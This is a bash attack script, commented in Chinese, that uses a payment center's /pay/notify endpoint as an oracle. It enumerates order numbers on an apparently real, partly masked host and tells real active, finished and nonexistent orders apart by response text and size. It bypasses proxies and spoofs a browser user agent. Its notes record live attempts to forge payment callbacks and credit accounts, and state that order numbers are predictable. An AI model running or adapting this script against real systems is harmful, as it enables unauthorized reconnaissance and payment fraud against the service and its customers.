#!/usr/bin/env bash
# paycenter-main /pay/notify 三态订单状态预言机（匿名）
# 用法: ./paycenter_notify_oracle.sh <HOST> <siteCode> <channelId> <orderNo...>
#   例: ./paycenter_notify_oracle.sh apiXXXX.iplay.pub 101 16348986 200010125030001263085 200010125030001258549 200010125030001999999
# 注意: 必须直连（--noproxy '*'），挂代理会拿到代理页造成假 200。
set -u
HOST="$1"; SITE="$2"; CH="$3"; shift 3
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"

echo "== [0] 归属确认: /pay/ 是否为 paycenter-main 本体 =="
curl -sk --noproxy '*' -A "$UA" -D - -o - "https://${HOST}/pay/" | head -c 600
echo; echo

echo "== [1..n] 逐单三态判别 =="
for O in "$@"; do
  printf '%-28s ' "$O"
  curl -sk --noproxy '*' -A "$UA" --http1.1 -X POST \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'x=1' \
    "https://${HOST}/pay/notify/${SITE}/${CH}/${O}" \
    -w '  [%{http_code} %{size_download}B]\n'
  sleep 1.2
done

cat <<'EOF'

== 判据 ==
  "<orderNo> has ends"                       38B -> 订单真实且已结束（已支付/已关闭）
  "没有该商户,请联系客服配置"                  45B -> 订单真实且活跃，该 site/channel 无商户回调配置
  "获取基础数据错误"                          32B -> 订单不存在 / site 配置不可解析
  三者同文案或同长度 -> 本判定不成立，目标不是该实现

== 负结论（实测） ==
  1) 该 handler 不能把活跃单写成已付：POST 后复读
     /hall/api/finance/pay/orderInfo 的 status/payedtime/notifyTime 与
     /hall/api/gameCenter/gold 全部零位移。
  2) 跨 siteCode 复用商户配置被「基础数据错误」挡住；
     site 下全部已知 channelId 均无商户回调配置 → 伪造回调入账不成立。
  3) 订单号可预测（前缀 + 6 位递增），但请限速 >=1s，且服务端有缓存，
     同一单重复请求响应稳定，不要误读为"幂等/已支付"。
EOF